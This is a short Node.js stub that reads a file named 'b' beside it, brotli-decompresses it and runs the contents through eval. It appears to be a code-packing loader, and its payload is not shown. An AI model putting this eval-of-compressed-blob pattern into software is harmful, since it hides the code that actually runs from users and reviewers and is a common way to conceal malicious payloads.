r=require
eval(
''+r('zlib').brotliDecompressSync(
(f=r('fs')).readFileSync(__dirname+'/b')))